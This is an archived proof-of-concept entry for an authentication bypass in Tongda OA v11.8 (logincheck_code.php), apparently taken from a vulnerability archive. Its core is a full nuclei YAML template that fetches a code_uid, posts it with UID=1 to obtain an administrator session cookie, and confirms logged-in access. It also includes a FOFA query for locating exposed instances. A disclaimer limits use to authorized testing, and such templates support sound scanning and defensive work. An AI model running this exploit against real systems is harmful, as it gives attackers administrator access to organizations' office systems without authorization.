---
title: 'tongda-login-code-authbypass: Tongda OA v11.8 logincheck_code.php - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-login-code-authbypass.yaml
biupoc_url: https://poc.biu.life/ti/MKwftA85bSVN0U1dRVMTjeD20v-e5u6cnyaQt-2R6Wnqdds8L4_ItfLKe9-0y2pkGGjDxJufI-UlC1pleEsd4YPbIuk9LQPJLSAZmavIXEl_-7eyXGp-rAd47zmdig9zC8J-KYU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-login-code-authbypass.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://s4e.io/tools/tongda-oa-authentication-bypass
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://github.com/SleepingBag945/dddd
- https://github.com/projectdiscovery/nuclei-templates
---

# tongda-login-code-authbypass: Tongda OA v11.8 logincheck_code.php - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MKwftA85bSVN0U1dRVMTjeD20v-e5u6cnyaQt-2R6Wnqdds8L4_ItfLKe9-0y2pkGGjDxJufI-UlC1pleEsd4YPbIuk9LQPJLSAZmavIXEl_-7eyXGp-rAd47zmdig9zC8J-KYU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a login bypass vulnerability in Tongda OA v11.8 logincheck_code.php, through which an attacker can log in to the system administrator background

## PoC

```yaml
id: tongda-login-code-authbypass

info:
  name: Tongda OA v11.8 logincheck_code.php - Authentication Bypass
  author: SleepingBag945
  severity: high
  description: |
    There is a login bypass vulnerability in Tongda OA v11.8 logincheck_code.php, through which an attacker can log in to the system administrator background
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 3
    fofa-query: app="TDXK-通达OA"
  tags: tongda,authbypass,vuln

http:
  - raw:
      - |
        GET /general/login_code.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /logincheck_code.php HTTP/1.1
        Host: {{Hostname}}

        CODEUID={{uid}}&UID=1
      - |
        GET /general/index.php?isIE=0&modify_pwd=0 HTTP/1.1
        Host: {{Hostname}}
        Cookie: PHPSESSID={{cookie}};

    extractors:
      - type: regex
        name: uid
        internal: true
        group: 1
        regex:
          - '"code_uid":"(.*?)"'

      - type: regex
        name: cookie
        internal: true
        part: header
        group: 1
        regex:
          - 'PHPSESSID=(.*?);'
    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && contains(body_1, "\"code_uid\":\"{") && contains(body_1,"\"status\":1")'
          - 'status_code_2 == 200 && contains(body_2,"index.php?isIE")'
          - 'status_code_2 == 200 && contains(header_2,"Set-Cookie")'
          - 'status_code_3 == 200 && !contains(body_3,"<title>用户未登录</title>")  && contains(body_3,"loginUser")'
        condition: and
# digest: 4a0a00473045022100c36963ae6f18f530fe28cdef1fc3e83bdb750c8903509c0bfa29e1bf99d377e002201759637a32f5ca0c52c00f0a375f151c40bdc465cf64f45d8490d098455a5d21:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-login-code-authbypass-tongda-oa-v11-8-logincheck-code-php-authentication-bypass.yaml`](../../pocs/2025/2025_tongda-login-code-authbypass-tongda-oa-v11-8-logincheck-code-php-authentication-bypass.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-login-code-authbypass.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://s4e.io/tools/tongda-oa-authentication-bypass
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://github.com/SleepingBag945/dddd
- https://github.com/projectdiscovery/nuclei-templates
